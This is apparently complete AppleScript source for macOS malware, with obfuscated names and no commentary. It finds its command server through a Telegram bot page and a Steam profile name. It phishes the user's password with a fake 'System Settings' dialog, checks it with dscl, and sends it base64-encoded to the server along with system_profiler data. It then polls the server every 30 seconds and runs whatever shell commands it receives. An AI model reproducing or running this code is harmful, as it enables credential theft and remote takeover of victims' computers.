property item0: ""
property item1: "ad9bc13f7f50318a1e7d6f8f95b7f479"

on item2(item13, item14)
    try
        set result to do shell script "dscl . authonly " & quoted form of item13 & space & quoted form of item14
        if result is not equal to "" then
            return false
        else
            return true
        end if
    on error
        return false
    end try
end item2

on item3(item13)
    if item2(item13, "") then
        return "N!O!P!A!S!S"
    else
        repeat
            try
                set result to display dialog "To run the application you need to change the settings for its operation\nPlease enter your password:" default answer "" with icon caution buttons {"Continue"} default button "Continue" giving up after 150 with title "System Settings" with hidden answer
                set item17 to text returned of result
                if item2(item13, item17) then return item17
            end try
        end repeat
    end if
end item3

on item4(inputText)
    set theQuoted to quoted form of inputText
    set theBase64 to do shell script "printf %s " & theQuoted & " | iconv -f UTF-8 -t UTF-8 | base64"
    return theBase64
end item4

on item5(inputText)
    set theQuoted to quoted form of inputText
    set theText to do shell script "printf %s " & theQuoted & " | base64 -d | iconv -f UTF-8 -t UTF-8"
    return theText
end item5

on item6(item15, item13)
    try
        set item26 to item0 & "bridge.php?item15=" & item15 & "&item13=" & item13 & "&oid=" & item1
        return do shell script "curl -s " & quoted form of item26
    on error
        return ""
    end try
end item6

on item7(item15, item13)
    try
        set item27 to item0 & "jobs/pull?item15=" & item15 & "&item13=" & item13 & "&oid=" & item1
        return do shell script "curl -s " & quoted form of item27
    on error parseErr
        return "notask"
    end try
end item7

on item8(item15, item13, item14)
    try
        set item26 to item0 & "bridge.php?item15=" & item15 & "&item13=" & item13 & "&password=" & item14 & "&oid=" & item1
        set item31 to do shell script "curl -s " & quoted form of item26
        if item31 contains "success" then
            return true
        else
            return false
        end if
    on error
        return false
    end try
end item8

on item9()
    try
        set item28 to do shell script "curl -s https://t.me/otherprofilebot | sed -n 's/.*<span dir=\"auto\">\\([^<]*\\)<\\/span>.*/\\1/p'"
        set item30 to "https://" & item28 & "/bridge.php?check=1"
        set item29 to "https://" & item28 & "/"
        set item31 to do shell script "curl -s " & quoted form of item30
        if item31 = "wait" then
            set item0 to item29
            return true
        end if
    end try
    try
        set item28 to do shell script "curl -s https://steamcommunity.com/id/anotherprofile | sed -n 's/.*<span class=\\\"actual_persona_name\\\">\\([^<]*\\)<\\/span>.*/\\1/p'"
        set item30 to "https://" & item28 & "/bridge.php?check=1"
        set item29 to "https://" & item28 & "/"
        set item31 to do shell script "curl -s " & quoted form of item30
        if item31 = "wait" then
            set item0 to item29
            return true
        end if
    end try
    return false
end item9

on item10(item16, item13)
    try
        set item21 to do shell script "system_profiler SPSoftwareDataType SPHardwareDataType SPDisplaysDataType -json"
        set item22 to "spec=" & item21 & "&item15=" & item16 & "&item13=" & item13 & "&oid=" & item1
        set item23 to quoted form of item22
        set item24 to "curl -s -X POST -d " & item23 & " " & quoted form of item0 & "bridge.php"
        set item25 to do shell script item24
        return true
    end try
    return false
end item10

on item11()
    set item13 to (system attribute "USER")
    set item16 to do shell script "system_profiler SPHardwareDataType | awk '/Hardware UUID/ { print $3 }'"
    set item17 to ""
    set item18 to ""
    set item32 to item6(item16, item13)
    if (item32 contains "error") then
        error "deadoid"
    end if
    if (item32 contains "newuser") or (item32 contains "nullpwd") then
        set item17 to item3(item13)
        if (item17 contains "N!O!P!A!S!S") then
            set item33 to "N!O!P!A!S!S"
            item8(item16, item13, item33)
            item10(item16, item13)
            return
        else
            set item18 to item4(item17)
            item8(item16, item13, item18)
            item10(item16, item13)
            return
        end if
    end if
    if (item32 contains "N!O!P!A!S!S") then
        if item2(item13, "") then
            return
        else
            set item17 to item3(item13)
            set item18 to item4(item17)
            item8(item16, item13, item18)
            return
        end if
    else
        set item19 to item5(item32)
        if item2(item13, item19) then
            -- pass
        else
            set item17 to item3(item13)
            if (item17 contains "N!O!P!A!S!S") then
                set item33 to "N!O!P!A!S!S"
                item8(item16, item13, item33)
            else
                set item18 to item4(item17)
                item8(item16, item13, item18)
            end if
        end if
    end if
end item11

on item12()
    set item13 to (system attribute "USER")
    set item16 to do shell script "system_profiler SPHardwareDataType | awk '/Hardware UUID/ { print $3 }'"
    repeat
        try
            set item20 to item7(item16, item13)
            if (item20 contains "notasks") then
                -- pass
            else
                try
                    do shell script "nohup sh -c " & quoted form of item20 & " > /dev/null 2>&1 < /dev/null &"
                end try
            end if
        end try
        delay 30
    end repeat
end item12

if item9() then
    item11()
    item12()
end if
